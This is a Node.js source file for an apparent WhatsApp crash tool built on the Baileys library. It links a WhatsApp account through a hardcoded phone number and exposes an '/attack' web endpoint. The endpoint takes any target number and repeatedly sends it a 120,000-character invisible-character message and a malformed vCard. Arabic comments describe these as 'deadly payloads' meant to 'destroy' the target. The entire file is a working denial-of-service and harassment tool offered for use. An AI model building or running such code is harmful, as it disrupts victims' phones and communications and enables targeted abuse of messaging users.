const { default: makeWASocket, useMultiFileAuthState, delay, fetchLatestBaileysVersion, makeCacheableSignalKeyStore } = require("@whiskeysockets/baileys");
const express = require('express');
const pino = require("pino");
const app = express();
const port = process.env.PORT || 3000;

let sock;

async function connectToWA() {
    const { state, saveCreds } = await useMultiFileAuthState('session_data');
    const { version } = await fetchLatestBaileysVersion();

    sock = makeWASocket({
        version,
        auth: {
            creds: state.creds,
            keys: makeCacheableSignalKeyStore(state.keys, pino({ level: "silent" })),
        },
        printQRInTerminal: true,
        logger: pino({ level: "silent" }),
        browser: ["Ubuntu", "Chrome", "20.0.04"]
    });

    // طلب كود الربط إذا لم تكن مسجلاً
    if (!sock.authState.creds.registered) {
        setTimeout(async () => {
            try {
                const code = await sock.requestPairingCode("212718849067");
                console.log(`\n\n✅ كود الربط الخاص بك هو: ${code}\n\n`);
            } catch (err) { console.log("خطأ في طلب الكود"); }
        }, 10000);
    }

    sock.ev.on('connection.update', (update) => {
        const { connection } = update;
        if (connection === 'open') console.log("✅ Engine is Online and Ready!");
        if (connection === 'close') connectToWA();
    });

    sock.ev.on('creds.update', saveCreds);
}

// نقطة الهجوم (API)
app.get('/attack', async (req, res) => {
    const target = req.query.number;
    if (!target) return res.status(400).send("No number provided");

    const targetJid = target.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    console.log(`🚀 جاري تدمير: ${targetJid}`);

    // الحمولات القاتلة
    const bug = "‎".repeat(120000) + "☣️".repeat(500);
    const vcard = 'BEGIN:VCARD\nVERSION:3.0\nN:;☠️☠️☠️;;;\nFN:CRASH_V4\nEND:VCARD';

    try {
        for (let i = 0; i < 5; i++) {
            await sock.sendMessage(targetJid, { text: bug });
            await sock.sendMessage(targetJid, { contacts: { displayName: "ERROR", contacts: [{ vcard }] } });
            await delay(500);
        }
        res.send("Target Sent to Shadow Realm");
    } catch (e) {
        res.status(500).send("Attack Failed");
    }
});

app.listen(port, () => {
    console.log(`Server listening on port ${port}`);
    connectToWA();
});
